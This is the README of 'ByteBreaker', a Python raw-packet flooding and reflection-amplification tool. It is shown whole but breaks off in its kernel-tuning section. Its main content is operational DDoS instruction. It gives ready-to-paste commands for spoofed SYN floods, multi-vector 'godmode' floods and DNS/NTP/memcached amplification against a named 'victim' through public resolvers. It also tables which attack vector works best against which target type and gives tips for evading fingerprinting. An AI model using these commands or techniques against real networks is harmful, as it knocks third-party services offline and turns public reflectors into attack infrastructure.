<div align="center">

<img src="logo.png" alt="ByteBreaker" width="360">

# ByteBreaker

**Raw packet transmission &amp; amplification engine — pure Python, zero dependencies.**

Build the packet. Own the wire. Send it faster than the kernel wants to.<br>
Then make someone else send it back.

[![Version](https://img.shields.io/badge/version-2.1-blueviolet?style=flat-square)](CHANGELOG.md)
[![Python](https://img.shields.io/badge/python-3.9%2B-3776AB?style=flat-square&logo=python&logoColor=white)](https://www.python.org/)
[![Platform](https://img.shields.io/badge/platform-linux%20%7C%20windows-6e7681?style=flat-square&logo=linux&logoColor=white)](#1-requirements)
[![Dependencies](https://img.shields.io/badge/dependencies-0-3fb950?style=flat-square)](#2-installation)
[![License](https://img.shields.io/badge/license-MIT-3fb950?style=flat-square)](LICENSE)
[![Status](https://img.shields.io/badge/status-experimental-d29922?style=flat-square)](#26-project-status)

<sub>An <strong>UNFORGOUND</strong> research project</sub>

</div>

---

> [!NOTE]
> **Command form.** Every command below is written as `sudo python3 bytebreaker.py …`.
> That form always works. `./bytebreaker.py` also works after `chmod +x bytebreaker.py`,
> but `python3` is the one to paste. Never `sudo python` — that may be Python 2 or absent.

---

## Overview

**ByteBreaker** is a raw packet transmission engine written in pure Python with zero dependencies. It does not use `scapy`, `libpcap`, or any compiled extension. Every byte on the wire is built by hand: IPv4 headers, TCP/UDP/ICMP headers, checksums, fragmentation, everything.

The kernel is treated as a transport, not an author. Where the kernel would add a header, ByteBreaker adds its own instead. Where the kernel would make one syscall per packet, ByteBreaker batches a thousand. Where the kernel would apply routing and conntrack, ByteBreaker goes underneath with `AF_PACKET` and skips both. Where the kernel would copy through the qdisc, ByteBreaker writes into a pre-mapped TX ring and rings the doorbell.

Version 2.1 adds a second engine on top: **reflection amplification with live feedback**. ByteBreaker spoofs the victim as source, fires small requests at reflectors, and then *measures the real bytes arriving back at the victim* instead of trusting a published amplification ratio. The number on screen is the number the victim's NIC sees.

It was written to answer a specific question: *how far can an interpreted language be pushed on packet transmission before the language becomes the limit?* The answer turned out to be "far enough to saturate a NIC, if you stop doing syscalls per packet."

---

## Quick reference card

```bash
# sanity: verify the checksum engine
sudo python3 bytebreaker.py --selftest

# single target, ICMP
sudo python3 bytebreaker.py -i 10.0.0.1

# UDP flood
sudo python3 bytebreaker.py -i 10.0.0.1 --udp -p 53

# SYN flood, spoofed sources
sudo python3 bytebreaker.py -i 10.0.0.1 --tcp --syn --spoof --src-range 10.9.0.0/16

# layer-2, jumbo, max effort
sudo python3 bytebreaker.py -i 10.0.0.1 --l2 --iface eth0 --godmode

# TX ring zero-copy
sudo python3 bytebreaker.py -i 10.0.0.1 --l2 --iface eth0 --mmap --batch 128

# rank reflectors for a victim
sudo python3 bytebreaker.py -i 203.0.113.9 -l refl.txt --amp dns,ntp --amp-probe

# amplification flood
sudo python3 bytebreaker.py -i 203.0.113.9 -l refl.txt --amp dns,ntp -t 300

# check a target before committing
sudo python3 bytebreaker.py -i 203.0.113.9 --probe --pmtu

# measure your own ceiling
sudo python3 bytebreaker.py --bench

# preview without sending
python3 bytebreaker.py -i 10.0.0.1 --godmode --dry-run

# show every flag
python3 bytebreaker.py -h
```

If you read nothing else, read this card and [Performance tuning](#15-performance-tuning). The defaults are deliberately conservative; the tuning section is where the tool actually comes alive.

---

## Contents

1. [Requirements](#1-requirements)
2. [Installation](#2-installation)
3. [First run](#3-first-run)
4. [Usage syntax](#4-usage-syntax)
5. [Command reference](#5-command-reference)
6. [Presets](#6-presets)
7. [Transmission modes](#7-transmission-modes)
8. [Attack vector guide](#8-attack-vector-guide)
9. [Amplification engine](#9-amplification-engine)
10. [Packet layout reference](#10-packet-layout-reference)
11. [Checksum engine](#11-checksum-engine)
12. [Examples](#12-examples)
13. [Reading the output](#13-reading-the-output)
14. [Benchmarking properly](#14-benchmarking-properly)
15. [Performance tuning](#15-performance-tuning)
16. [Troubleshooting](#16-troubleshooting)
17. [Routers and embedded hosts](#17-routers-and-embedded-hosts)
18. [Architecture](#18-architecture)
19. [Comparison with other tools](#19-comparison-with-other-tools)
20. [Limits and honest expectations](#20-limits-and-honest-expectations)
21. [FAQ](#21-faq)
22. [Glossary](#22-glossary)
23. [Roadmap](#23-roadmap)
24. [Changelog](#24-changelog)
25. [Responsible use](#25-responsible-use)
26. [Project status](#26-project-status)
27. [Contributing](#27-contributing)
28. [License](#28-license)
29. [Credits](#29-credits)

---

## 1. Requirements

| Item | Requirement | Notes |
|---|---|---|
| OS | Linux 5.4+ | Primary platform. `sendmmsg`, `AF_PACKET`, and `PACKET_TX_RING` all required for full speed. |
| OS (secondary) | Windows 10+ | Works, no `sendmmsg`, no `AF_PACKET`, no TX ring. Expect 5–10× slower. |
| Python | 3.9+ | Standard library only. Nothing to `pip install`. |
| Privileges | `root` / Administrator | Raw sockets need `CAP_NET_RAW`. Without it, the tool degrades to `ping`. |
| Architecture | x86_64 recommended | 32-bit hosts work on the `sendmmsg`-less path. `--mmap` is 64-bit only. |
| NIC | Wired Ethernet | Wi-Fi halves throughput and adds jitter. |
| Kernel sysctls | Writable | See [Performance tuning](#15-performance-tuning). |

**Linux capability without root** — if you cannot run as root, grant the capability instead:

```bash
sudo setcap cap_net_raw,cap_net_admin+eip /usr/bin/python3.11
```

Verify:

```bash
getcap "$(readlink -f "$(which python3)")"
```

---

## 2. Installation

```bash
git clone https://github.com/34zY/ByteBreaker
cd ByteBreaker
chmod +x bytebreaker.py        # optional, only enables ./bytebreaker.py
sudo python3 bytebreaker.py --selftest
```

That is the entire install. There is no build step, no virtualenv, no dependency resolution. If Python runs on the box, ByteBreaker runs on the box.

<details>
<summary><strong>Kali Linux</strong></summary>

`python3` ships with Kali. If it is missing for any reason:

```bash
sudo apt update && sudo apt install -y python3
```

Run from the project directory with `sudo python3 bytebreaker.py …`. If you see
`bash: ./bytebreaker.py: Permission denied`, you either skipped `chmod +x` or the
filesystem is mounted `noexec` — use the `python3` form, which ignores both.

`sudo` is required for raw sockets. `setcap` on the interpreter is an alternative,
but it applies to *every* Python script you run, so most people stick with `sudo`.

</details>

<details>
<summary><strong>Windows</strong></summary>

Install Python 3.9+ from python.org, then from an **Administrator** PowerShell:

```powershell
python bytebreaker.py -i 192.168.1.1 --batch 32
```

No `sendmmsg`, no `AF_PACKET`, no `--mmap`, no `--l2`. `--spoof` works. Expect 5–10× below Linux.

</details>

---

## 3. First run

Before trusting any number the tool reports, establish what your machine can actually do:

```bash
sudo python3 bytebreaker.py --bench
```

`--bench` floods loopback for five seconds and reports achieved packets per second. It is the same engine, the same syscall path, the same everything — just a target that cannot be the bottleneck. Whatever it prints is your ceiling. Anything lower against a real target is either the path or the target, never the tool.

Typical loopback results:

| Hardware | Loopback pps |
|---|---|
| Modern x86, 8 threads, `--batch 512` | 900k – 1.6M |
| Modern x86, 8 threads, `--mmap --batch 512` | 1.4M – 2.4M |
| Modern x86, single thread, `--batch 64` | 180k – 350k |
| Older x86 / laptop | 80k – 200k |
| Windows, same class | 30k – 90k |

Then run a real target:

```bash
sudo python3 bytebreaker.py -i 192.168.1.1 -d 10
```

---

## 4. Usage syntax

```
bytebreaker.py (-i TARGET | -l FILE | --bench) [OPTIONS]
bytebreaker.py -i VICTIM -l REFLECTORS --amp SVC[,SVC] [OPTIONS]
```

`-i` and `-l` are mutually exclusive. `--bench` needs no target and ignores both.

> [!IMPORTANT]
> **In amplification mode the roles flip.** `-i` is the *victim* (the spoofed source), and `-l` is the *reflector* list. `-p` is ignored because the service port comes from the `--amp` service table.

**Everything after the target is optional.** The tool runs correctly with `-i` alone and picks sane values for all fifty-odd other parameters. Flags exist to *change* behaviour, never to *enable* it.

Argument resolution order, highest priority first:

1. `--dry-run` (print and exit)
2. `--probe` / `--pmtu` (probe and exit)
3. Preset flags (`--godmode`, `--hardcore`, `--profile`)
4. Explicit flags
5. Built-in defaults

Presets overwrite explicit flags only for the parameters they define. See [Presets](#6-presets).

### Renamed or folded since 2.0

| Old | Now |
|---|---|
| `--stats-json` | `--json` |
| `--burst` | pacing burst is always one `--batch` |
| `--pool` | fixed template pool, `--batch` slots |
| `--ip-id random\|seq` | always sequential, one ID per datagram, shared across its fragments |
| `--auto` | folded into defaults: batch is memory-clamped automatically |
| `--no-hdrincl` | removed; `IP_HDRINCL` is always on |

---

## 5. Command reference

### 5.1 Target selection

| Flag | Default | Range | Description |
|---|---|---|---|
| `-i, --target IP\|HOST` | — | — | Single IPv4 address or resolvable hostname. In `--amp` mode: the **victim**. |
| `-l, --list FILE` | — | ≤10 MB | Targets, one per line. Extensions `.txt`, `.list`, `.conf`. `#` starts a comment. Duplicates and unresolvable names dropped. Hard cap 4096. In `--amp` mode: the **reflector list**. |
| `--bench` | off | — | Loopback self-test. Implies a 5 second duration if `-d` is absent. |

### 5.2 Volume and scheduling

| Flag | Default | Range | Description |
|---|---|---|---|
| `-t, --threads N` | `500` | 1–20000 | Sender threads per process **per target**. Total = `threads × procs × targets`. |
| `-P, --procs N` | `0` | 0–64 | Worker processes. `0` resolves to CPU count, capped at 16. |
| `-r, --rate N` | `0` | 0–5 000 000 | **Total** pps across every worker, enforced by a token bucket. `0` = unthrottled. |
| `-d, --duration S` | `0` | 0–86400 | Wall-clock run time. `0` = until interrupted. |
| `--batch N` | `64` | 1–1024 | Packets per `sendmmsg` call. The single biggest throughput lever. Silently reduced when `batch × size` exceeds ~2 MiB of templates per thread; `--dry-run` shows the final value. |
| `--sndbuf BYTES` | `8 MiB` | 0–1 GiB | Socket send buffer. Uses `SO_SNDBUFFORCE` (bypasses `wmem_max`) when root. |

> [!TIP]
> Thread count is the least important throughput knob. Doubling `--batch` does far more than doubling `-t`.

### 5.3 Packet construction

| Flag | Default | Range | Description |
|---|---|---|---|
| `-s, --size N` | `1472` | 8–65507 | Layer-4 length: ICMP message, UDP header + payload, or TCP header + payload. |
| `--jumbo` | off | — | Shorthand for the maximum single-datagram size. |
| `-p, --port N` | `80` | 1–65535 | Destination port. Ignored in `--amp` mode. |
| `--ttl N` | `64` | 1–255 | IP time-to-live. |
| `--ttl-jitter N` | `0` | 0–64 | Per-packet random TTL offset of ±N. Defeats TTL fingerprinting. |
| `--tos N` | `0` | 0–255 | IP TOS / DSCP byte. `184` = EF expedited forwarding. |
| `--window N` | `65535` | 1–65535 | TCP window field. |
| `--df` | off | — | Set the Don't-Fragment bit on unfragmented datagrams. |
| `--no-checksum` | off | — | Emit zero transport checksums. ~15% CPU saved, slightly less plausible traffic. |

### 5.4 Protocol and vector

| Flag | Default | Description |
|---|---|---|
| `--icmp` | *(default)* | Raw ICMP. |
| `--udp` | — | Raw UDP. |
| `--tcp` | — | Raw TCP. Needs at least one flag from the block below. |
| `--syn` | — | SYN flag (0x002). Half-open connection attempts. |
| `--ack` | — | ACK flag (0x010). Enables per-packet random acknowledgement numbers. |
| `--psh` | — | PSH flag (0x008). |
| `--rst` | — | RST flag (0x004). |
| `--fin` | — | FIN flag (0x001). |
| `--urg` | — | URG flag (0x020). |
| `--xmas` | — | FIN+PSH+URG (0x029). Christmas-tree signature. |
| `--null` | — | Zero flags (0x000). |
| `--tcp-opts` | off | Realistic MSS / SACK-permitted / window-scale options. Costs 12 bytes, raises plausibility sharply. |
| `--mix SPEC` | — | Blend vectors by weight, e.g. `syn:50,udp:30,icmp:20`. Weights normalised. |
| `--frag N` | `1` | Split each datagram into N IP fragments. |
| `--icmp-type T` | `echo` | `echo`, `timestamp`, or `mask`. Changes the ICMP message layout. |

Flags stack: `--tcp --syn --psh` produces SYN+PSH.

### 5.5 Source and path

| Flag | Default | Description |
|---|---|---|
| `--spoof` | off | Draw source addresses from the spoof pool. Forced on by `--amp`, pool pinned to the victim. |
| `--src-range CIDR` | — | Append a CIDR block to the spoof pool. Repeatable. Max 65536 addresses per range. |
| `--src-file FILE` | — | File of addresses or CIDRs for the spoof pool. |
| `--l2` | auto | Force `AF_PACKET` layer-2 injection. Linux only. |
| `--iface NAME` | — | Bind to a named interface. Mandatory for `--l2` and `--mmap`. |
| `--mark N` | `0` | `SO_MARK` for policy routing, multi-WAN selection, or nftables matching. |
| `--mmap` | off | Transmit through a pre-mapped `PACKET_TX_RING`. Requires `--l2`, 64-bit, Linux. Falls back silently. |
| `--no-qbypass` | off | Do not set `PACKET_QDISC_BYPASS` on layer-2 sockets. |

### 5.6 Amplification

| Flag | Default | Description |
|---|---|---|
| `--amp SVC[,SVC]` | — | Enable amplification. Services: `dns`, `ntp`, `ssdp`, `memcached`, `cldap`, `snmp`, `wsd`, `mdns`, `chargen`, `qotd`, `tftp`, `rip`. |
| `-l FILE` | — | Reflector list. Required in this mode. |
| `--reflector-file FILE` | — | Alternate reflector list flag, same as `-l` here. |
| `--amp-probe` | off | 3 spoofed requests per reflector, then a measured ratio table, sorted. Does not flood. |

A reply listener starts automatically in `--amp` mode and reports real reply pps plus the measured amplification factor at the victim. See [Amplification engine](#9-amplification-engine).

### 5.7 Probing

| Flag | Default | Description |
|---|---|---|
| `--probe` | off | ICMP RTT plus TCP state on the chosen port, 80 and 443. Prints and exits. |
| `--pmtu` | off | Binary-search the path MTU with DF packets. Prints and exits. Combine with `--probe`. |

### 5.8 System and output

| Flag | Default | Description |
|---|---|---|
| `--pin` | off | Pin each worker process to a fixed CPU core. |
| `--nice N` | `0` | Renice workers. Negative values need root. |
| `--no-respawn` | off | Disable automatic dead-worker recovery. |
| `--profile NAME` | — | Preset bundle: `syn`, `udp`, `icmp`, `mixed`, `amp`, `bench`. |
| `--hardcore` | — | Preset. See [Presets](#6-presets). |
| `--godmode` | — | Preset. See [Presets](#6-presets). |
| `--selftest` | — | Verify IP and transport checksums by full recomputation, including a fragmented case. Exits non-zero on failure. |
| `--dry-run` | off | Print the resolved configuration and exit. |
| `--json` | off | One JSON object per interval. Disables the dashboard. |
| `--no-tui` | off | Disable the dashboard. |
| `--report FILE` | — | JSON summary on exit: duration, totals, average pps, per-target counts. |
| `--log FILE` | — | Append CSV rows: `timestamp,target,pps,mbps`. |
| `-v, --verbose` | off | Hex-dump one sample frame per target. |
| `-h, --help` | — | Print usage and exit. |

---

## 6. Presets

Presets are shortcuts for a bundle of flags. They apply before explicit flags, so anything on the command line still wins.

| Preset | Sets | Intended for |
|---|---|---|
| `--hardcore` | `--udp`, max size, `-P $(nproc)`, `-t 200`, `--pin` | Maximum bandwidth on a strong host, single vector |
| `--godmode` | `--l2`, `--mix syn:35,udp:35,icmp:30`, `--spoof`, max size, `--frag 2`, `--pin` | Maximum effort, multiple vectors, source churn |
| `--profile amp` | `--amp dns,ntp,ssdp` | Reflection work without retyping the service list |
| `--profile mixed` | `--mix syn:40,udp:35,icmp:25` | Multi-vector without a hand-written spec |

`--godmode` is loud. On a weak host, start with `--hardcore` and work upward. It also forces `--frag 2`, so per-frame payload halves while the frame count doubles; the batch is clamped accordingly.

Always preview a preset before committing:

```bash
python3 bytebreaker.py -i 203.0.113.10 --godmode --dry-run
```

---

## 7. Transmission modes

ByteBreaker selects the fastest mode the environment allows, in this order:

| # | Mode | Requires | Spoof | Fragment | Header control |
|---|---|---|---|---|---|
| 1 | `AF_PACKET` + TX ring (`--l2 --mmap`) | Linux, root, 64-bit, same L2 segment | Yes | Yes | Full L2–L4 |
| 2 | `AF_PACKET` (`--l2`) | Linux, root, same L2 segment | Yes | Yes | Full L2–L4 |
| 3 | `IPPROTO_RAW` + `IP_HDRINCL` | root / `CAP_NET_RAW` | Yes | Yes | Full L3–L4 |
| 4 | `ping` subprocess | Python only | No | No | None |

Mode 4 is the fallback. It spawns `ping` in counted batches, costing a process per few hundred packets, landing around 300–800 pps. If the stats line says `PING`, you are not root or raw sockets are blocked — fix that before tuning anything else.

Mode 1 writes completed frames into a pre-mapped ring and rings a doorbell per batch, so the kernel never copies the payload through the qdisc. If ring setup fails — old kernel, 32-bit build, `mmap` refusal — the worker silently drops to mode 2 with the same frame layout.

`--l2` requires the gateway or target MAC. ByteBreaker resolves it from the ARP table, warming the entry with a throwaway UDP datagram if absent. Off-subnet targets resolve to the gateway MAC; the IP header still carries the real destination, so forwarding works normally.

---

## 8. Attack vector guide

| Vector | Flags | Resource stressed | Best against |
|---|---|---|---|
| ICMP echo | *(default)* | Softirq, CPU | Sanity checks, reachability, cheap load |
| ICMP timestamp / mask | `--icmp-type timestamp` | Different ICMP paths, older stacks | Filtering odd ICMP types |
| UDP, random ports | `--udp -p 0` | Socket lookup, conntrack table | Stateful firewalls, NAT gateways |
| UDP, fixed port | `--udp -p 53` | One application socket | DNS, game servers, VPN concentrators |
| TCP SYN | `--tcp --syn` | SYN backlog, `struct sock` allocation | HTTP/TLS endpoints, load balancers |
| SYN + spoof | `--tcp --syn --spoof` | Backlog **and** per-source buckets | SYN-cookie thresholds, per-IP ratelimits |
| IP fragments | `--frag 8` | Reassembly queues, `ipfrag` tables | Hosts with small fragment buffers |
| Layer-2 | `--l2` | Everything, minus routing overhead | Same-subnet targets, transparent bridges |
| Mix | `--mix syn:40,udp:30,icmp:30` | Several paths concurrently | Targets with per-protocol ratelimits |
| Amplification | `--amp dns,ntp` | Reflector uplink **and** victim downlink | Any victim, bandwidth-wise |

```text
Is the target on the same L2 segment?
├─ Yes ──> --l2 for maximum throughput, or default ICMP for a quick check
└─ No
   ├─ Do you need return traffic? ──> no --spoof
   └─ Do you need state exhaustion? ──> --spoof --src-range
      ├─ Target has a stateful firewall? ──> --udp -p 0, or --tcp --syn
      └─ Target is a plain host? ──> --tcp --syn (backlog) or --frag (reassembly)

Want bandwidth instead of CPU?
└─ --amp <service> with a reflector list, then --amp-probe first to rank them
```

---

## 9. Amplification engine

Reflection flips the geometry. You do not need bandwidth to hurt a victim's bandwidth; you need small requests and reflectors that answer with something bigger, all with the victim's address as the source.

ByteBreaker builds the request per service, spoofs the victim, sends to reflectors, and then **listens**. A raw UDP listener in its own process reads every reply heading for the victim, counts packets and bytes, and attributes them per reflector. Two numbers come out:

- **reply pps** — what the victim is actually receiving
- **amplification factor** — reply bytes ÷ sent bytes, cumulative

Both are measured, not quoted from a blog post. Ratios vary enormously by reflector and by hour; a dead or rate-limited reflector shows up as a flat zero within seconds and can be dropped.

### Workflow

**1. Build a reflector list.** One IP per line, `#` for comments:

```text
# public resolvers
8.8.8.8
1.1.1.1
9.9.9.9
```

**2. Rank them before committing.**

```bash
sudo python3 bytebreaker.py -i 203.0.113.9 -l refl.txt --amp dns --amp-probe
```

```text
    x14.62   8.8.8.8        1462 B back / 100 B out
    x11.07   1.1.1.1        1107 B back / 100 B out
    x0.00    9.9.9.9           0 B back / 100 B out
```

Reflectors at or near `x0.00` are filtered, dead, or rate-limited. Cut them.

**3. Flood with the survivors.**

```bash
sudo python3 bytebreaker.py -i 203.0.113.9 -l refl_clean.txt --amp dns,ntp -t 300 -P 4
```

### Services

| Service | Port | Typical ratio | Notes |
|---|---|---|---|
| `dns` | 53 | 4–60× | Random 8-char label + EDNS0; defeats caches |
| `ntp` | 123 | 3–200× | `monlist`; huge when open |
| `memcached` | 11211 | 10–5000× | Only if UDP is left enabled; the loudest option |
| `cldap` | 389 | 10–70× | rootDSE query against domain controllers |
| `snmp` | 161 | 3–30× | Random request-id, needs `public` community |
| `ssdp` | 1900 | 3–30× | Consumer CPE, printers, media boxes |
| `wsd` | 3702 | 5–40× | Windows discovery, chatty by design |
| `mdns` | 5353 | 2–15× | LAN-local, weak over WAN |
| `chargen` | 19 | 1–300× | Ancient but brutal when open |
| `qotd` | 17 | 1–10× | Small |
| `tftp` | 69 | 1–5× | Small, useful for path checks |
| `rip` | 520 | 1–20× | Router advertisements |

> [!WARNING]
> **Spoofing forfeits the handshake.** Nothing completes. Reflectors answer, the victim RSTs, everybody forgets. Some networks (CGNAT, strict uRPF, some VPS providers) drop forged sources before they leave the path — test with one small run first.

> [!NOTE]
> Ratios are per-reflector, not per-service. Always probe. Always re-probe on a different day. UDP checksums are computed properly; a zero checksum invites silent drops at strict middleboxes.

---

## 10. Packet layout reference

Every header below is constructed in user space, byte for byte, from `struct.pack`.

### IPv4 header (20 bytes, emitted)

```text
 0                   1                   2                   3
 0 1 2 3 4 5 6 7 8 9 0 1 2 3 4 5 6 7 8 9 0 1 2 3 4 5 6 7 8 9 0 1
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|Version|  IHL  |Type of Service|          Total Length         |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|         Identification        |Flags|      Fragment Offset    |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|  Time to Live |    Protocol   |         Header Checksum       |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|                       Source Address                          |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|                    Destination Address                        |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
```

`Version`/`IHL` fixed at `0x45` (IPv4, five 32-bit words, no options). `Identification` increments per datagram and is shared across that datagram's fragments. `Flags` carries DF (`--df`) or MF during fragmentation. `Checksum` is recomputed every packet.

### TCP header (20 bytes, emitted)

```text
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|          Source Port          |       Destination Port        |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|                        Sequence Number                        |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|                    Acknowledgment Number                      |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|  Data |           |U|A|P|R|S|F|                               |
| Offset| Reserved  |R|C|S|S|Y|I|            Window             |
|       |           |G|K|H|T|N|N|                               |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|           Checksum            |         Urgent Pointer        |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
```

Sequence numbers advance by a fixed prime stride per packet so successive SYNs look like a real stack rather than a counter. With `--ack`, acknowledgement numbers are randomised per packet and folded into the checksum. Data offset is `5 + len(options)/4`.

### UDP header (8 bytes, emitted)

```text
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|          Source Port          |       Destination Port        |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|            Length             |           Checksum            |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
```

Source ports walk a fixed stride through the ephemeral range. Checksum is computed over the pseudo-header plus datagram, and coerced to `0xFFFF` if it lands on zero (zero means "no checksum" in IPv4).

### ICMP echo (8 bytes, emitted)

```text
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|     Type      |     Code      |           Checksum            |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|           Identifier          |        Sequence Number        |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
```

Type 8, code 0. Identifier and sequence both vary per packet. `--icmp-type timestamp` (type 13) and `mask` (type 17) start the random payload later in the message, leaving their fixed fields zeroed.

### Ethernet header (14 bytes, `--l2` only)

```text
+-------------------------------+-------------------------------+
|      Destination MAC (6)      |        Source MAC (6)         |
+-------------------------------+-------------------------------+
|         EtherType 0x0800      |
+-------------------------------+
```

---

## 11. Checksum engine

A naive implementation computes the one's-complement checksum over the whole packet, every packet. At 1472 bytes that is ~736 16-bit words per packet, and it dominates runtime once spoofing forces a per-packet source address.

ByteBreaker computes it **incrementally**. The payload's partial sum is computed once when the buffer pool is built. Per packet, only the volatile words are added:

| Packet type | Volatile words |
|---|---|
| ICMP | identifier, sequence |
| UDP | source address (2), source port |
| TCP | source address (2), source port, sequence (2), acknowledgement (2) |

That is three to seven 16-bit additions instead of seven hundred. The identity is the standard one's-complement fold:

```text
S = Σ words  (mod 2^16 − 1)
C = ~S
```

```python
def fold(s):
    while s >> 16:
        s = (s & 0xFFFF) + (s >> 16)
    return ~s & 0xFFFF
```

The static partial is stored per pool slot at build time. Nothing about the payload is ever re-summed.

`--no-checksum` skips the transport checksum entirely. Most stacks accept a zero UDP checksum on IPv4 by specification; TCP checksum zero is invalid, so the flag mainly pays off on UDP and ICMP workloads.

`--selftest` rebuilds ICMP, UDP, TCP, and a fragmented datagram, then verifies both checksum regions by full recomputation. Run it after any change to the frame builder.

---

## 12. Examples

```bash
# baseline ICMP, ten seconds
sudo python3 bytebreaker.py -i 192.168.1.1 -d 10

# rate-capped UDP to a DNS resolver
sudo python3 bytebreaker.py -i 203.0.113.10 --udp -p 53 -r 200000

# SYN flood with a /16 spoof pool and realistic TCP options
sudo python3 bytebreaker.py -i 203.0.113.10 --tcp --syn --tcp-opts \
  --spoof --src-range 10.9.0.0/16

# layer-2 UDP with jumbo frames on a named interface
sudo python3 bytebreaker.py -i 192.168.1.50 --l2 --iface eth0 --udp --jumbo

# same, but through the TX ring
sudo python3 bytebreaker.py -i 192.168.1.50 --l2 --iface eth0 --mmap --batch 128

# multi-vector with fragmentation, 4-way
sudo python3 bytebreaker.py -i 203.0.113.10 --mix syn:50,udp:30,icmp:20 --frag 4 --batch 128

# target list, 8 processes, CSV logged
sudo python3 bytebreaker.py -l targets.txt -P 8 -t 200 --log run.csv

# multi-WAN host, tag traffic for the second uplink
sudo python3 bytebreaker.py -i 203.0.113.10 --mark 0x2 --iface eth1

# probe, rank reflectors, then flood with a report
sudo python3 bytebreaker.py -i 203.0.113.9 --probe --pmtu
sudo python3 bytebreaker.py -i 203.0.113.9 -l refl.txt --amp dns,ntp --amp-probe
sudo python3 bytebreaker.py -i 203.0.113.9 -l refl.txt --amp dns,ntp -t 300 \
  -P 4 -d 120 --report amp.json

# fully resolved config, nothing sent
python3 bytebreaker.py -i 203.0.113.10 --godmode --dry-run

# maximum effort, explicit
sudo python3 bytebreaker.py -i 203.0.113.10 --godmode --iface eth0 --l2 --mmap --pin
```

---

## 13. Reading the output

```text
[>>] 203.0.113.10 | 412300 pps | 4891.72 Mbps | tx=2.1M
[==] TOTAL 4891.72 Mbps | procs=8/8 | workers=1600
```

| Field | Meaning |
|---|---|
| `pps` | Packets per second for this target over the last interval |
| `Mbps` | Megabits per second at wire size (`payload + 28` header bytes) |
| `tx=` | Cumulative packets sent to this target |
| `procs=` | Live workers versus requested. A falling left number means crashes. |
| `replies=` | `--amp` only: reply packets per second arriving at the victim |

The `Mbps` figure is wire-rate, not payload-rate. A 1472-byte payload occupies 1500 bytes on the wire; the calculation uses 1500. Comparing it against `ifstat` should roughly match.

### Dashboard

On a TTY the tool takes over the screen: header with mode and worker count, live pps / Mbps / error counters, a 56-sample sparkline, a per-target table, and in `--amp` mode a reflector table sorted by measured amplification.

| Key | Action |
|---|---|
| `q` / `Esc` | Quit |
| `p` / `Space` | Pause (workers stopped, respawned on resume) |

The dashboard disables itself for `--json`, `--log`, `--no-tui`, non-TTY stdout, and when `curses` is unavailable.

`Ctrl+C` prints a per-target summary and total. `SIGTERM` behaves identically.

With `--log`, rows are appended as `timestamp,target,pps,mbps`. With `--json`, each interval emits:

```json
{"t":1766000000.0,"target":"203.0.113.10","pps":412300,"mbps":4891.72}
```

With `--report`, a JSON summary lands on disk at exit:

```json
{
  "duration_s": 120.004,
  "targets": ["8.8.8.8", "1.1.1.1"],
  "victim": "203.0.113.9",
  "mix": ["udp"],
  "size": 1472,
  "frag": 1,
  "threads": 300,
  "procs": 4,
  "packets": {"8.8.8.8": 4211337, "1.1.1.1": 4100988},
  "total_packets": 8312325,
  "avg_pps": 69269.1
}
```

---

## 14. Benchmarking properly

Most "tool X is faster" claims are measurement error. To get numbers worth comparing:

1. Run `--bench` first. That is your ceiling. Nothing beats it.
2. Fix `-t`, `-P`, and `-d` across runs. Vary exactly one parameter.
3. Discard the first interval. Buffers and ARP entries are still warming.
4. Read `pps` from `--json`, not from the formatted line.
5. Cross-check with `ifstat` or `/proc/net/dev` deltas. If the NIC disagrees, trust the NIC.
6. Benchmark against a target that is not the bottleneck — ideally a switch port or a loopback bridge.

If `--batch` increases pps, you are syscall-bound and should keep raising it. If it stops mattering, you have hit the NIC or the softirq path and further tuning belongs in [Performance tuning](#15-performance-tuning), not in flags.

> [!IMPORTANT]
> Never benchmark amplification against a ratio you read somewhere. Measure it with `--amp-probe` on your own path, at your own hour, from your own address. Published numbers describe someone else's network.

---

## 15. Performance tuning

The kernel's stock limits are the real ceiling. These come first, before any flag.

```bash
# socket buffer ceilings
sudo sysctl -w net.core.wmem_max=134217728
sudo sysctl -w net.core.wmem_default=134217728
sudo sysctl -w net.core.rmem_max=134217728
sudo sysctl -w net.core.rmem_default=134217728

# packet queue depth
sudo sysctl -w net.core.netdev_max_backlog=250000
sudo sysctl -w net.core.dev_weight=256
sudo sysctl -w net.core.netdev_budget=600

# raw source port range
sudo sysctl -w net.ipv4.ip_local_port_range="1024 65535"

